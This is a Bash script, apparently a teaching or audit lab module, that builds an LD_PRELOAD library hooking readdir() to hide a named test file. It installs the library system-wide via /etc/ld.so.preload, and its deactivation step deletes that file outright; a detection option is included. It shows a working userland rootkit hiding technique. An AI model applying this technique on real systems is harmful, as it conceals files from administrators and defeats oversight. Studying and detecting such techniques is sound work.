#!/usr/bin/env bash
set -euo pipefail

echo "[*] Configurando modulo #9: Demostracion educativa controlada de ocultamiento..."

mkdir -p /opt/rcr_edu

cat << 'EOF' > /opt/rcr_edu/ocultar_demo.c
#define _GNU_SOURCE
#include <dirent.h>
#include <dlfcn.h>
#include <string.h>

/* Demostracion educativa controlada (Elemento 9):
 * Intercepta readdir() en espacio de usuario para ocultar unicamente
 * el archivo de prueba "rcr_oculto_demo.txt".
 */
static struct dirent *(*orig_readdir)(DIR *dirp) = NULL;

struct dirent *readdir(DIR *dirp) {
    if (!orig_readdir) {
        orig_readdir = dlsym(RTLD_NEXT, "readdir");
    }
    struct dirent *entry;
    while ((entry = orig_readdir(dirp)) != NULL) {
        if (strcmp(entry->d_name, "rcr_oculto_demo.txt") == 0) {
            continue;
        }
        return entry;
    }
    return NULL;
}
EOF

gcc -shared -fPIC /opt/rcr_edu/ocultar_demo.c -o /opt/rcr_edu/libocultar_demo.so -ldl

cat << 'EOF' > /opt/rcr_edu/rcr_oculto_demo.txt
Archivo de prueba para demostracion educativa controlada (#9).
Codigo de verificacion: RCR-AUDIT-09-5104
EOF

cat << 'EOF' > /opt/rcr_edu/control_demo.sh
#!/usr/bin/env bash
set -euo pipefail

LIB="/opt/rcr_edu/libocultar_demo.so"

case "${1:-}" in
  activar)
    echo "$LIB" > /etc/ld.so.preload
    echo "[+] Demostracion activada en /etc/ld.so.preload"
    ;;
  desactivar)
    rm -f /etc/ld.so.preload
    echo "[+] Demostracion desactivada"
    ;;
  detectar)
    echo "[*] Revisando /etc/ld.so.preload:"
    cat /etc/ld.so.preload 2>/dev/null || echo "(vacio / no presente)"
    echo "[*] Revisando ldd /bin/ls:"
    ldd /bin/ls | grep -E "ocultar|preload" || echo "(sin librerias inyectadas)"
    ;;
  *)
    echo "Uso: sudo $0 {activar|desactivar|detectar}"
    exit 1
    ;;
esac
EOF

chmod 755 /opt/rcr_edu/control_demo.sh
chmod 644 /opt/rcr_edu/ocultar_demo.c /opt/rcr_edu/rcr_oculto_demo.txt /opt/rcr_edu/libocultar_demo.so
